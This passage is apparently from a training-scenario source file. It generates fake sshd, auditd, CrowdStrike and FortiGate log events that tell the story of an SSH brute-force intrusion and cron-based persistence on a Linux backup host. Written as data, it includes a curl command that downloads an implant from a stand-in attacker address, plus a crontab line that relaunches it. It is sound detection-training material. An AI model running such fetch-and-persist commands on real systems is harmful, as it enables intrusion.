/**
 * Events-only half of the ./linuxSshPersistence.ts scenario pack.
 *
 * The dashboard's live feed runs in the browser (attackStories.ts), so what it
 * imports ships in a public /_next/static chunk. The answer key (questions,
 * answers, explanations, IOCs, killchain, narrative) stays in the builder in
 * ./linuxSshPersistence.ts, which composes this module on the server. Keep anything
 * answer-bearing out of this file: every visitor can read it.
 */
import type { TelemetryEvent } from "@/lib/sim/types";
import { makeSha256 } from "@/lib/sim/iocs";
import { csProcess, csNetwork, csAlert } from "@/lib/sim/emitters/crowdstrike";

/** Telemetry half of `buildLinuxSshPersistenceScenario`: the events and the story title, no answer key. */
export function linuxSshPersistenceScenarioEvents() {
  const B = new Date("2026-04-14T21:40:00Z").getTime();
  const T = (ms: number) => new Date(B + ms).toISOString();
  const MIN = 60_000;
  const SEC = 1_000;

  const host = {
    name: "nix-bkp-01",
    fqdn: "nix-bkp-01.northwind-logistics.io",
    // One address. The perimeter firewall DNATs the published SSH port to this
    // host, so every host-side log (sshd, auditd, Falcon) sees its own private
    // address, the public VIP only exists on the firewall.
    privateIp: "10.40.2.15",
    sshPort: 2202,
    os: "Ubuntu 22.04.4 LTS",
  };

  // Story-specific infrastructure, none of these addresses appear in another storyline.
  const attacker = {
    // Two guessing nodes: one spraying names that do not exist, one working the real account.
    guessA: "203.0.113.26",
    guessB: "203.0.113.101",
    // The address that actually logs in. It appears in NONE of the failure records.
    success: "203.0.113.119",
    payloadHost: "203.0.113.38",
    // The one hosting-provider address the dropped binary keeps opening TLS sessions to.
    checkin: "203.0.113.144",
  };

  // The legitimate nightly backup's object-storage repository (benign control).
  const backupRepo = { domain: "s3.eu-central-003.backblazeb2.com", ip: "149.137.140.21", bucket: "nw-nix-bkp-01" };

  const implantHash = makeSha256("elf_x86_64_static_fontconfig_kworker_2026_04");
  const implantDir = "/home/svc-backup/.cache/.fontconfig";
  const implantPath = `${implantDir}/kworker`;
  const payloadUrl = `http://${attacker.payloadHost}/updates/kworker`;
  // The line the per-user crontab carries; cron runs it through /bin/sh -c every 30 minutes.
  const cronLine = `${implantPath} >/dev/null 2>&1`;

  // EDR↔scenario integration (Phase 4): one incident. Host-primary Linux
  // intrusion → edr_scope "edr". The sshd/auditd and firewall rows are pivot and
  // transport evidence; the Falcon detection on the masqueraded process is the
  // alert-grade row the shift is paged on.
  const INCIDENT = "inc:lsp:1";

  // FortiGate traffic row. Inbound rows are the published SSH port (VIP, DNAT to the host);
  // outbound rows go through the catch-all policy. Sessions that have ended are "close" rows
  // with volume and duration; a session still open is an "accept" row.
  const SSH_VIP = "192.0.2.62";
  const fgRow = (id: string, ts: string, o: {
    src: string; srcport: string; dst?: string; dstport?: string; outbound?: boolean; action: "accept" | "close";
    service?: string; srccountry?: string; dstcountry?: string; sent?: number; rcvd?: number; duration?: number; description: string;
  }): TelemetryEvent => {
    const out = !!o.outbound;
    const dst = o.dst ?? SSH_VIP;
    const dstport = o.dstport ?? String(host.sshPort);
    return {
      id, ts, source: "firewall", vendor: "FortiGate", event_type: "net_connection", hostname: host.name,
      src_ip: o.src, src_port: Number(o.srcport), dst_ip: dst, dst_port: Number(dstport), protocol: "tcp",
      severity: "informational", description: o.description,
      ...(o.sent !== undefined ? { network: { bytes_out: o.sent, bytes_in: o.rcvd } } : {}),
      raw: {
        "data.type": "traffic",
        "data.subtype": "forward",
        ...(o.action === "close" ? { "data.logid": "0000000013" } : {}),
        "data.level": "notice",
        "data.action": o.action,
        "data.srcip": o.src,
        "data.srcport": o.srcport,
        "data.srcintf": out ? "port3" : "wan1",
        "data.dstip": dst,
        "data.dstport": dstport,
        "data.dstintf": out ? "wan1" : "port3",
        "data.proto": "6",
        "data.policyid": out ? "42" : "17",
        "data.policyname": out ? "Allow-Outbound-Internet" : "Allow-SSH-2202-Inbound",
        "data.service": o.service ?? "SSH",
        ...(o.srccountry ? { "data.srccountry": o.srccountry } : {}),
        ...(o.dstcountry ? { "data.dstcountry": o.dstcountry } : {}),
        "data.trandisp": out ? "snat" : "dnat",
        ...(out ? {} : { "data.tranip": host.privateIp, "data.tranport": String(host.sshPort) }),
        ...(o.sent !== undefined ? { "data.sentbyte": o.sent, "data.rcvdbyte": o.rcvd ?? 0 } : {}),
        ...(o.duration !== undefined ? { "data.duration": o.duration } : {}),
        "data.vd": "root",
      },
    };
  };

  const events: TelemetryEvent[] = [
    // ── 0. BENIGN CONTROL, the admin's VPN connection, which gives the corporate egress address ─
    {
      id: "lsp_00_admin_vpn",
      ts: T(-4 * MIN),
      source: "vpn",
      vendor: "Cisco AnyConnect",
      event_type: "vpn_login",
      user_email: "d.okonkwo@northwind-logistics.io",
      src_ip: "192.0.2.149",
      severity: "informational",
      expected_verdict: "fp",
      description:
        "d.okonkwo connected to the corporate remote-access VPN from 192.0.2.149 and was assigned 10.99.3.21. The gateway VPN-GW-01 egresses from the public address 192.0.2.60.",
      fp_explanation:
        "The administrator's own remote-access session from home, minutes before the publickey SSH login from the gateway's egress 192.0.2.60: the context for that login, not part of the intrusion.",
      raw: {
        "event.action": "vpn-session-established",
        "cisco.asa.message_id": "722022",
        "cisco.asa.username": "d.okonkwo",
        "cisco.asa.tunnel_group": "NW-RA-VPN",
        "cisco.asa.group_policy": "GP-NW-ADMINS",
        "cisco.asa.session_type": "SSL",
        "cisco.asa.public_ip": "192.0.2.149",
        "cisco.asa.assigned_ip": "10.99.3.21",
        "cisco.asa.client_version": "Cisco Secure Client 5.1.2.42",
        "cisco.asa.session_id": "551907",
        "observer.name": "VPN-GW-01",
        "observer.ip": "192.0.2.60",
        "event.outcome": "success",
      },
    },

    // ── 1. BENIGN DISCRIMINATOR, the admin's own SSH session ──────────────────
    {
      id: "lsp_01_admin_ssh",
      ts: T(0),
      source: "linux_audit",
      vendor: "Linux auditd (OpenSSH)",
      event_type: "ssh_login",
      hostname: host.name,
      user_email: "d.okonkwo@northwind-logistics.io",
      user_title: "Linux Systems Administrator",
      src_ip: "192.0.2.60",
      dst_ip: host.privateIp,
      dst_port: host.sshPort,
      protocol: "tcp",
      severity: "informational",
      expected_verdict: "fp",
      mitre_technique: "T1078",
      mitre_tactic: "Initial Access",
      description:
        "sshd on nix-bkp-01 logged 'Accepted publickey for d.okonkwo from 192.0.2.60 port 58114', the corporate VPN egress address.",
      fp_explanation:
        "This is a legitimate admin session and the control case for the auth log. Three things separate it from the login at 22:38: the method is publickey (a key cannot be guessed, so no password campaign can produce this line), the source is the corporate VPN egress rather than a hosting-provider address, and there is not a single failed authentication from 192.0.2.60 anywhere in the log. Alerting on 'SSH login to an internet-exposed host' alone flags this session and is wrong.",
      authentication: { method: "publickey", result: "success" },
      raw: {
        // sshd's own authpriv line, the only record that names the authentication method.
        "data.program_name": "sshd",
        "data.srcip": "192.0.2.60",
        "data.srcport": "58114",
        "data.dstport": "2202",
        "data.dstuser": "d.okonkwo",
        "system.auth.ssh.method": "publickey",
        "system.auth.ssh.event": "Accepted",
        "syslog.program": "sshd",
        "syslog.pid": "1788",
        "syslog.hostname": host.name,
        "syslog.facility": "authpriv",
        "event.original": `Apr 14 21:40:00 ${host.name} sshd[1788]: Accepted publickey for d.okonkwo from 192.0.2.60 port 58114 ssh2: ED25519 SHA256:q1WvR7k0mUe3xYc9hJbT2nZpLd4fA8sGoQ6iEtN5uXw`,
      },
    },

    // ── 2. Password guessing, a name that does not exist ──────────────────────
    {
      id: "lsp_02_unknown_user",
      ts: T(31 * MIN),
      source: "linux_audit",
      vendor: "Linux auditd",
      event_type: "ssh_failed",
      hostname: host.name,
      src_ip: attacker.guessA,
      dst_ip: host.privateIp,
      dst_port: host.sshPort,
      protocol: "tcp",
      severity: "medium",
      mitre_technique: "T1110.001",
      mitre_tactic: "Credential Access",
      description:
        "auditd on nix-bkp-01 recorded a failed sshd PAM authentication from 203.0.113.26 with acct=\"?\", the username tried does not exist on the host.",
      authentication: { method: "password", result: "failure" },
      raw: {
        // Linux-PAM writes acct="?" when the user is unknown (PAM_USER_UNKNOWN), the
        // attempted name is deliberately not recorded. auid/ses are unset: nobody is logged in yet.
        "data.program_name": "sshd",
        "data.srcip": attacker.guessA,
        "data.srcport": "44118",
        "data.dstport": "2202",
        "data.audit.type": "USER_AUTH",
        "data.audit.acct": "?",
        "data.audit.addr": attacker.guessA,
        "data.audit.uid": "0",
        "data.audit.auid": "4294967295",
        "data.audit.ses": "4294967295",
        "data.audit.exe": "/usr/sbin/sshd",
        "data.audit.terminal": "ssh",
        "data.audit.op": "PAM:authentication",
        "data.audit.grantors": "?",
        "data.audit.res": "failed",
      },
    },

    fgRow("lsp_02a_fw_inbound_ssh", T(31 * MIN + 3 * SEC), {
      src: attacker.guessA, srcport: "44118", action: "close", srccountry: "Netherlands", sent: 3_944, rcvd: 3_212, duration: 3,
      description: "Firewall closed a 3-second inbound session from 203.0.113.26:44118 to the SSH VIP on port 2202 under the Allow-SSH-2202-Inbound rule, translated to 10.40.2.15.",
    }),

    // ── 3. Password guessing, the real service account ────────────────────────
    {
      id: "lsp_03_failed_svcbackup",
      ts: T(52 * MIN),
      source: "linux_audit",
      vendor: "Linux auditd",
      event_type: "ssh_failed",
      hostname: host.name,
      src_ip: attacker.guessB,
      dst_ip: host.privateIp,
      dst_port: host.sshPort,
      protocol: "tcp",
      severity: "medium",
      mitre_technique: "T1110.001",
      mitre_tactic: "Credential Access",
      description:
        "auditd on nix-bkp-01 recorded a failed sshd PAM authentication for the existing account svc-backup from 203.0.113.101.",
      authentication: { method: "password", result: "failure" },
      raw: {
        "data.program_name": "sshd",
        "data.srcip": attacker.guessB,
        "data.srcport": "39562",
        "data.dstport": "2202",
        "data.audit.type": "USER_AUTH",
        "data.audit.acct": "svc-backup",
        "data.audit.addr": attacker.guessB,
        "data.audit.uid": "0",
        "data.audit.auid": "4294967295",
        "data.audit.ses": "4294967295",
        "data.audit.exe": "/usr/sbin/sshd",
        "data.audit.terminal": "ssh",
        "data.audit.op": "PAM:authentication",
        "data.audit.grantors": "?",
        "data.audit.res": "failed",
      },
    },

    fgRow("lsp_03a_fw_inbound_ssh", T(52 * MIN + 3 * SEC), {
      src: attacker.guessB, srcport: "39562", action: "close", srccountry: "Romania", sent: 3_980, rcvd: 3_208, duration: 3,
      description: "Firewall closed a 3-second inbound session from 203.0.113.101:39562 to the SSH VIP on port 2202 under the Allow-SSH-2202-Inbound rule, translated to 10.40.2.15.",
    }),
    // ── 3b. The guessing run against svc-backup, sampled (R7): the same PAM failure from the two
    //        guessing addresses, roughly every 35 seconds until shortly before the login that worked.
    ...[0, 1, 2, 3, 4, 5, 6, 7, 8].map((n): TelemetryEvent => {
      const ip = n % 3 === 1 ? attacker.guessA : attacker.guessB;
      const port = String(39610 + n * 53);
      return {
        id: `lsp_03c_failed_svcbackup_${String(n + 1).padStart(2, "0")}`,
        ts: T(52 * MIN + 30 * SEC + n * 35 * SEC),
        source: "linux_audit",
        vendor: "Linux auditd",
        event_type: "ssh_failed",
        hostname: host.name,
        src_ip: ip,
        dst_ip: host.privateIp,
        dst_port: host.sshPort,
        protocol: "tcp",
        severity: "medium",
        mitre_technique: "T1110.001",
        mitre_tactic: "Credential Access",
        description: `auditd on nix-bkp-01 recorded another failed sshd PAM authentication for svc-backup from ${ip}, source port ${port}.`,
        authentication: { method: "password", result: "failure" },
        raw: {
          "data.program_name": "sshd",
          "data.srcip": ip,
          "data.srcport": port,
          "data.dstport": "2202",
          "data.audit.type": "USER_AUTH",
          "data.audit.acct": "svc-backup",
          "data.audit.addr": ip,
          "data.audit.uid": "0",
          "data.audit.auid": "4294967295",
          "data.audit.ses": "4294967295",
          "data.audit.exe": "/usr/sbin/sshd",
          "data.audit.terminal": "ssh",
          "data.audit.op": "PAM:authentication",
          "data.audit.grantors": "?",
          "data.audit.res": "failed",
        },
      };
    }),
    fgRow("lsp_03b_fw_inbound_ssh", T(58 * MIN - 2 * SEC), {
      src: attacker.success, srcport: "41772", action: "accept", srccountry: "Romania",
      description: "Firewall accepted an inbound session from 203.0.113.119:41772 to the SSH VIP on port 2202 under the Allow-SSH-2202-Inbound rule, translated to 10.40.2.15.",
    }),

    // ── 4. The login that worked, sshd's line names the method ────────────────
    {
      id: "lsp_04_accepted_password",
      ts: T(58 * MIN),
      source: "linux_audit",
      vendor: "Linux auditd (OpenSSH)",
      event_type: "ssh_login",
      hostname: host.name,
      src_ip: attacker.success,
      dst_ip: host.privateIp,
      dst_port: host.sshPort,
      protocol: "tcp",
      severity: "high",
      mitre_technique: "T1078",
      mitre_tactic: "Initial Access",
      description:
        "sshd on nix-bkp-01 logged 'Accepted password for svc-backup from 203.0.113.119 port 41772'.",
      authentication: { method: "password", result: "success" },
      raw: {
        "data.program_name": "sshd",
        "data.srcip": attacker.success,
        "data.srcport": "41772",
        "data.dstport": "2202",
        "data.dstuser": "svc-backup",
        "system.auth.ssh.method": "password",
        "system.auth.ssh.event": "Accepted",
        "syslog.program": "sshd",
        "syslog.pid": "1859",
        "syslog.hostname": host.name,
        "syslog.facility": "authpriv",
        "event.original": `Apr 14 22:38:00 ${host.name} sshd[1859]: Accepted password for svc-backup from 203.0.113.119 port 41772 ssh2`,
      },
    },

    // ── 5. The same login as auditd records it, the session id later rows carry ─
    {
      id: "lsp_05_session_open",
      ts: T(58 * MIN + 1 * SEC),
      source: "linux_audit",
      vendor: "Linux auditd",
      event_type: "ssh_login",
      hostname: host.name,
      src_ip: attacker.success,
      dst_ip: host.privateIp,
      dst_port: host.sshPort,
      protocol: "tcp",
      severity: "high",
      mitre_technique: "T1078",
      mitre_tactic: "Initial Access",
      description:
        "auditd USER_LOGIN on nix-bkp-01: login id=1004 from 203.0.113.119 opened session 41 on /dev/pts/0, res=success.",
      authentication: { method: "password", result: "success" },
      raw: {
        // USER_LOGIN is written when the session OPENS, after pam_loginuid has set the
        // login uid, so auid/ses are populated here and not on the pre-auth USER_AUTH lines.
        "data.program_name": "sshd",
        "data.srcip": attacker.success,
        "data.srcport": "41772",
        "data.dstport": "2202",
        "data.dstuser": "svc-backup",
        "data.audit.type": "USER_LOGIN",
        "data.audit.acct": "svc-backup",
        "data.audit.uid": "0",
        "data.audit.auid": "1004",
        "data.audit.ses": "41",
        "data.audit.exe": "/usr/sbin/sshd",
        "data.audit.terminal": "/dev/pts/0",
        "data.audit.addr": attacker.success,
        "data.audit.op": "login",
        "data.audit.res": "success",
      },
    },

    csProcess({
      id: "lsp_05b_bash", ts: T(58 * MIN + 2 * SEC), host: host.name, user: "svc-backup", srcIp: host.privateIp,
      processName: "bash", processPath: "/usr/bin/bash", cmdline: "-bash", parentName: "sshd", parentPid: 1862, pid: 1877,
      sha256: makeSha256("usr_bin_bash_ubuntu2204"), runAsUser: "svc-backup",
      extra: { "crowdstrike.UID": "1004", "crowdstrike.GID": "1004" },
      description: "A login shell, -bash (pid 1877), started for svc-backup on nix-bkp-01, parent the session sshd (pid 1862, sshd: svc-backup@pts/0).",
    }),

    // ── 6. First command in the session ────────────────────────────────────────
    {
      id: "lsp_06_whoami",
      ts: T(60 * MIN),
      source: "linux_audit",
      vendor: "Linux auditd",
      event_type: "linux_execve",
      hostname: host.name,
      src_ip: attacker.success,
      severity: "low",
      mitre_technique: "T1033",
      mitre_tactic: "Discovery",
      description:
        "auditd SYSCALL (execve) on nix-bkp-01: session 41, auid 1004, tty pts0 ran /usr/bin/id from its shell (ppid 1877).",
      process: {
        name: "id",
        pid: 1901,
        path: "/usr/bin/id",
        parent_name: "bash",
        parent_pid: 1877,
        user: "svc-backup",
      },
      raw: {
        "data.audit.type": "SYSCALL",
        "data.audit.arch": "c000003e",
        "data.audit.syscall": "59",
        "data.audit.success": "yes",
        "data.audit.exit": "0",
        "data.audit.ppid": "1877",
        "data.audit.pid": "1901",
        "data.audit.auid": "1004",
        "data.audit.uid": "1004",
        "data.audit.gid": "1004",
        "data.audit.euid": "1004",
        "data.audit.egid": "1004",
        "data.audit.suid": "1004",
        "data.audit.fsuid": "1004",
        "data.audit.tty": "pts0",
        "data.audit.ses": "41",
        "data.audit.comm": "id",
        "data.audit.exe": "/usr/bin/id",
        "data.audit.key": "exec-tracking",
      },
    },

    // ── 7. THE PRIVILEGE BOUNDARY ──────────────────────────────────────────────
    {
      id: "lsp_07_sudo_denied",
      ts: T(61 * MIN),
      source: "linux_audit",
      vendor: "Linux auditd",
      event_type: "sudo_command",
      hostname: host.name,
      src_ip: attacker.success,
      severity: "medium",
      mitre_technique: "T1033",
      mitre_tactic: "Discovery",
      description:
        "auditd USER_CMD on nix-bkp-01: session 41 (uid 1004) ran `sudo -l` from terminal pts/0, res=failed.",
      process: {
        name: "sudo",
        pid: 1908,
        path: "/usr/bin/sudo",
        parent_name: "bash",
        parent_pid: 1877,
        cmdline: "sudo -l",
        user: "svc-backup",
      },
      raw: {
        "data.audit.type": "USER_CMD",
        "data.audit.pid": "1908",
        "data.audit.uid": "1004",
        "data.audit.auid": "1004",
        "data.audit.ses": "41",
        "data.audit.cwd": "/home/svc-backup",
        "data.audit.cmd": "7375646F202D6C",
        "data.audit.terminal": "pts/0",
        "data.audit.exe": "/usr/bin/sudo",
        "data.audit.res": "failed",
      },
    },

    // ── 8. Payload download ────────────────────────────────────────────────────
    {
      id: "lsp_08_payload_download",
      ts: T(64 * MIN),
      source: "edr",
      vendor: "CrowdStrike Falcon",
      event_type: "process_create",
      hostname: host.name,
      src_ip: host.privateIp,
      dst_ip: attacker.payloadHost,
      dst_port: 80,
      protocol: "tcp",
      severity: "high",
      mitre_technique: "T1105",
      mitre_tactic: "Command and Control",
      description:
        "svc-backup ran curl on nix-bkp-01 with parent bash: GET http://203.0.113.38/updates/kworker over plain HTTP, output written to /home/svc-backup/.cache/.fontconfig/kworker.",
      process: {
        name: "curl",
        pid: 1934,
        path: "/usr/bin/curl",
        parent_name: "bash",
        parent_pid: 1877,
        cmdline: `curl -fsSL ${payloadUrl} -o ${implantPath}`,
        user: "svc-backup",
        hash: { sha256: makeSha256("usr_bin_curl_ubuntu2204") },
      },
      file: {
        name: "kworker",
        path: implantPath,
        sha256: implantHash,
        size: 2_871_296,
      },
      network: {
        url: payloadUrl,
        method: "GET",
        status: 200,
        bytes_in: 2_871_296,
        bytes_out: 214,
      },
      raw: {
        "crowdstrike.event_simpleName": "ProcessRollup2",
        "crowdstrike.FileName": "curl",
        "crowdstrike.FilePath": "/usr/bin/",
        "crowdstrike.ImageFileName": "/usr/bin/curl",
        "crowdstrike.CommandLine": `curl -fsSL ${payloadUrl} -o ${implantPath}`,
        "crowdstrike.RawProcessId": "1934",
        "crowdstrike.ParentBaseFileName": "bash",
        "crowdstrike.UserName": "svc-backup",
        "crowdstrike.UID": "1004",
        "crowdstrike.GID": "1004",
        "crowdstrike.SHA256HashData": makeSha256("usr_bin_curl_ubuntu2204"),
        "crowdstrike.event_platform": "Lin",
        "crowdstrike.ComputerName": host.name,
      },
    },

    fgRow("lsp_08a_fw_payload_http", T(64 * MIN + 9 * SEC), {
      src: host.privateIp, srcport: "49830", dst: attacker.payloadHost, dstport: "80", outbound: true, action: "close", service: "HTTP", dstcountry: "Netherlands",
      sent: 318, rcvd: 2_872_104, duration: 8,
      description: "Firewall closed an 8-second outbound HTTP session from nix-bkp-01 (10.40.2.15:49830) to 203.0.113.38:80 under the Allow-Outbound-Internet rule, 318 bytes sent and 2,872,104 received.",
    }),

    // ── 9. Making it executable ────────────────────────────────────────────────
    {
      id: "lsp_09_chmod",
      ts: T(66 * MIN),
      source: "linux_audit",
      vendor: "Linux auditd",
      event_type: "file_modify",
      hostname: host.name,
      severity: "medium",
      mitre_technique: "T1564.001",
      mitre_tactic: "Stealth",
      description:
        "auditd PATH (key perm-mod) on nix-bkp-01: /home/svc-backup/.cache/.fontconfig/kworker is now mode 0100755, ouid 1004, ogid 1004.",
      process: {
        name: "chmod",
        pid: 1941,
        path: "/usr/bin/chmod",
        parent_name: "bash",
        parent_pid: 1877,
        cmdline: `chmod 755 ${implantPath}`,
        user: "svc-backup",
      },
      file: { name: "kworker", path: implantPath, sha256: implantHash },
      raw: {
        "data.audit.type": "SYSCALL",
        "data.audit.arch": "c000003e",
        "data.audit.syscall": "268",
        "data.audit.success": "yes",
        "data.audit.exit": "0",
        "data.audit.ppid": "1877",
        "data.audit.pid": "1941",
        "data.audit.auid": "1004",
        "data.audit.uid": "1004",
        "data.audit.gid": "1004",
        "data.audit.euid": "1004",
        "data.audit.egid": "1004",
        "data.audit.ses": "41",
        "data.audit.comm": "chmod",
        "data.audit.exe": "/usr/bin/chmod",
        "data.audit.key": "perm-mod",
        "data.audit.file.name": implantPath,
        "data.audit.file.mode": "0100755",
        "data.audit.file.ouid": "1004",
        "data.audit.file.ogid": "1004",
        "data.audit.file.nametype": "NORMAL",
      },
    },

    // ── 10. USER-LEVEL CRON PERSISTENCE ────────────────────────────────────────
    {
      id: "lsp_10_user_crontab",
      ts: T(68 * MIN),
      source: "linux_audit",
      vendor: "Linux auditd",
      event_type: "linux_cron",
      hostname: host.name,
      severity: "high",
      mitre_technique: "T1053.003",
      mitre_tactic: "Persistence",
      description:
        "auditd PATH (key cron-mod) on nix-bkp-01: /var/spool/cron/crontabs/svc-backup created (objtype=CREATE) at mode 0100600, ouid 1004, ogid 102.",
      process: {
        name: "crontab",
        pid: 1958,
        path: "/usr/bin/crontab",
        parent_name: "bash",
        parent_pid: 1877,
        cmdline: "crontab -",
        user: "svc-backup",
      },
      file: {
        name: "svc-backup",
        path: "/var/spool/cron/crontabs/svc-backup",
      },
      raw: {
        // /usr/bin/crontab is setgid crontab(102): egid/sgid/fsgid become 102 while
        // uid/euid stay 1004, the file it creates is therefore ouid=1004 ogid=102.
        "data.audit.type": "SYSCALL",
        "data.audit.arch": "c000003e",
        "data.audit.syscall": "257",
        "data.audit.success": "yes",
        "data.audit.exit": "4",
        "data.audit.ppid": "1877",
        "data.audit.pid": "1958",
        "data.audit.auid": "1004",
        "data.audit.uid": "1004",
        "data.audit.gid": "1004",
        "data.audit.euid": "1004",
        "data.audit.egid": "102",
        "data.audit.sgid": "102",
        "data.audit.fsgid": "102",
        "data.audit.ses": "41",
        "data.audit.comm": "crontab",
        "data.audit.exe": "/usr/bin/crontab",
        "data.audit.key": "cron-mod",
        "data.audit.file.name": "/var/spool/cron/crontabs/svc-backup",
        "data.audit.file.mode": "0100600",
        "data.audit.file.ouid": "1004",
        "data.audit.file.ogid": "102",
        "data.audit.file.nametype": "CREATE",
      },
    },

    // ── 10b. The implant is started from the shell ─────────────────────────────
    csProcess({
      id: "lsp_10b_kworker_run", ts: T(69 * MIN + 50 * SEC), host: host.name, user: "svc-backup", srcIp: host.privateIp,
      processName: "kworker", processPath: implantPath, cmdline: implantPath, parentName: "bash", parentPid: 1877, pid: 1974,
      sha256: implantHash, runAsUser: "svc-backup", mitre: "T1036.004", tactic: "Stealth", severity: "medium",
      extra: { "crowdstrike.UID": "1004", "crowdstrike.GID": "1004" },
      description:
        "kworker started from /home/svc-backup/.cache/.fontconfig/ on nix-bkp-01 as svc-backup, parent bash (pid 1877), no arguments.",
    }),

    // ── 11. FIRST ALERT, Falcon flags the masqueraded process ─────────────────
    {
      ...csAlert({
        id: "lsp_11_kworker_detection", ts: T(70 * MIN), host: host.name, user: "svc-backup", srcIp: host.privateIp,
        threatName: "KernelThreadNameFromUserHome",
        detail: "A process named after a kernel thread was started from a hidden directory under a user home.",
        tactic: "Stealth", technique: "Masquerade Task or Service", mitre: "T1036.004", action: "detected", severity: "high",
        runAsUser: "svc-backup", processName: "kworker", processPath: implantPath, cmdline: implantPath, sha256: implantHash, pid: 1974,
        parentPath: "/usr/bin/bash",
        description:
          "Falcon detection (High, Stealth) on nix-bkp-01: process kworker started from /home/svc-backup/.cache/.fontconfig/ as svc-backup, parent bash, no arguments; disposition detect-only.",
      }),
      edr_scope: "edr",   // host-primary Linux intrusion → investigated in the EDR console
    },

    // ── 12. The flagged process opens an outbound connection ───────────────────
    {
      id: "lsp_12_implant_connect",
      ts: T(70 * MIN + 20 * SEC),
      source: "edr",
      vendor: "CrowdStrike Falcon",
      event_type: "net_connection",
      hostname: host.name,
      src_ip: host.privateIp,
      src_port: 51734,
      dst_ip: attacker.checkin,
      dst_port: 443,
      protocol: "tcp",
      severity: "high",
      mitre_technique: "T1071.001",
      mitre_tactic: "Command and Control",
      description:
        "Falcon network event on nix-bkp-01: kworker opened a TCP connection from 10.40.2.15:51734 to 203.0.113.144:443.",
      process: {
        name: "kworker",
        pid: 1974,
        path: implantPath,
        parent_name: "bash",
        parent_pid: 1877,
        cmdline: implantPath,
        user: "svc-backup",
        hash: { sha256: implantHash },
      },
      raw: {
        "crowdstrike.event_simpleName": "NetworkConnectIP4",
        "crowdstrike.ContextBaseFileName": "kworker",
        "crowdstrike.LocalAddressIP4": host.privateIp,
        "crowdstrike.LocalPort": "51734",
        "crowdstrike.RemoteAddressIP4": attacker.checkin,
        "crowdstrike.RemotePort": "443",
        "crowdstrike.Protocol": "6",
        "crowdstrike.ConnectionDirection": "0",
        "crowdstrike.event_platform": "Lin",
        "crowdstrike.ComputerName": host.name,
      },
    },

    // ── 13. The same session at the perimeter ──────────────────────────────────
    {
      id: "lsp_13_checkin_session_1",
      ts: T(70 * MIN + 23 * SEC),
      source: "firewall",
      vendor: "FortiGate",
      event_type: "net_connection",
      hostname: host.name,
      src_ip: host.privateIp,
      src_port: 51734,
      dst_ip: attacker.checkin,
      dst_port: 443,
      protocol: "tcp",
      severity: "medium",
      mitre_technique: "T1071.001",
      mitre_tactic: "Command and Control",
      description:
        "Firewall closed a 3-second session from nix-bkp-01 (10.40.2.15:51734) to 203.0.113.144:443 under the Allow-Outbound-Internet rule, 1,912 bytes sent, 4,388 received.",
      network: { bytes_out: 1_912, bytes_in: 4_388 },
      raw: {
        "data.type": "traffic",
        "data.subtype": "forward",
        "data.logid": "0000000013",
        "data.level": "notice",
        "data.action": "close",
        "data.srcip": host.privateIp,
        "data.srcport": "51734",
        "data.srcintf": "port3",
        "data.dstip": attacker.checkin,
        "data.dstport": "443",
        "data.dstintf": "wan1",
        "data.proto": "6",
        "data.policyid": "42",
        "data.policyname": "Allow-Outbound-Internet",
        "data.service": "HTTPS",
        "data.dstcountry": "Germany",
        "data.sentbyte": 1_912,
        "data.rcvdbyte": 4_388,
        "data.duration": 3,
        "data.vd": "root",
      },
    },

    // ── 14. Five minutes later: the same shape again ───────────────────────────
    {
      id: "lsp_14_checkin_session_2",
      ts: T(75 * MIN + 23 * SEC),
      source: "firewall",
      vendor: "FortiGate",
      event_type: "net_connection",
      hostname: host.name,
      src_ip: host.privateIp,
      src_port: 51790,
      dst_ip: attacker.checkin,
      dst_port: 443,
      protocol: "tcp",
      severity: "medium",
      mitre_technique: "T1071.001",
      mitre_tactic: "Command and Control",
      description:
        "Five minutes later the firewall closed another 3-second session from nix-bkp-01 (10.40.2.15:51790) to 203.0.113.144:443 under the same rule, 1,904 bytes sent, 4,388 received.",
      network: { bytes_out: 1_904, bytes_in: 4_388 },
      raw: {
        "data.type": "traffic",
        "data.subtype": "forward",
        "data.logid": "0000000013",
        "data.level": "notice",
        "data.action": "close",
        "data.srcip": host.privateIp,
        "data.srcport": "51790",
        "data.srcintf": "port3",
        "data.dstip": attacker.checkin,
        "data.dstport": "443",
        "data.dstintf": "wan1",
        "data.proto": "6",
        "data.policyid": "42",
        "data.policyname": "Allow-Outbound-Internet",
        "data.service": "HTTPS",
        "data.dstcountry": "Germany",
        "data.sentbyte": 1_904,
        "data.rcvdbyte": 4_388,
        "data.duration": 3,
        "data.vd": "root",
      },
    },

    {
      id: "lsp_14b_cron_syslog",
      ts: T(80 * MIN),
      source: "linux_audit",
      vendor: "Linux auditd",
      event_type: "linux_cron",
      hostname: host.name,
      severity: "informational",
      description:
        `cron on nix-bkp-01 logged CRON[2229]: (svc-backup) CMD (${cronLine}).`,
      raw: {
        "syslog.program": "CRON",
        "syslog.pid": "2229",
        "syslog.hostname": host.name,
        "syslog.facility": "cron",
        "event.original": `Apr 14 23:00:00 ${host.name} CRON[2229]: (svc-backup) CMD (${cronLine})`,
        "cron.user": "svc-backup",
        "cron.command": cronLine,
      },
    },

    // ── 15. The crontab fires, its command line is the persisted entry ────────
    {
      id: "lsp_15_cron_relaunch",
      ts: T(80 * MIN),
      source: "edr",
      vendor: "CrowdStrike Falcon",
      event_type: "process_create",
      hostname: host.name,
      src_ip: host.privateIp,
      severity: "medium",
      mitre_technique: "T1053.003",
      mitre_tactic: "Persistence",
      description:
        `cron on nix-bkp-01 started /bin/sh -c '${cronLine}' as svc-backup.`,
      process: {
        name: "sh",
        pid: 2231,
        path: "/usr/bin/dash",
        parent_name: "cron",
        parent_pid: 2229,
        cmdline: `/bin/sh -c ${cronLine}`,
        user: "svc-backup",
        hash: { sha256: makeSha256("usr_bin_dash_ubuntu2204") },
      },
      raw: {
        "crowdstrike.event_simpleName": "ProcessRollup2",
        "crowdstrike.FileName": "dash",
        "crowdstrike.FilePath": "/usr/bin/",
        "crowdstrike.ImageFileName": "/usr/bin/dash",
        "crowdstrike.CommandLine": `/bin/sh -c ${cronLine}`,
        "crowdstrike.RawProcessId": "2231",
        "crowdstrike.ParentBaseFileName": "cron",
        "crowdstrike.UserName": "svc-backup",
        "crowdstrike.UID": "1004",
        "crowdstrike.GID": "1004",
        "crowdstrike.SHA256HashData": makeSha256("usr_bin_dash_ubuntu2204"),
        "crowdstrike.event_platform": "Lin",
        "crowdstrike.ComputerName": host.name,
      },
    },

    // ── 16. BENIGN DISCRIMINATOR, the nightly backup job starts ───────────────
    {
      id: "lsp_16_backup_job",
      ts: T(95 * MIN),
      source: "edr",
      vendor: "CrowdStrike Falcon",
      event_type: "process_create",
      hostname: host.name,
      src_ip: host.privateIp,
      severity: "informational",
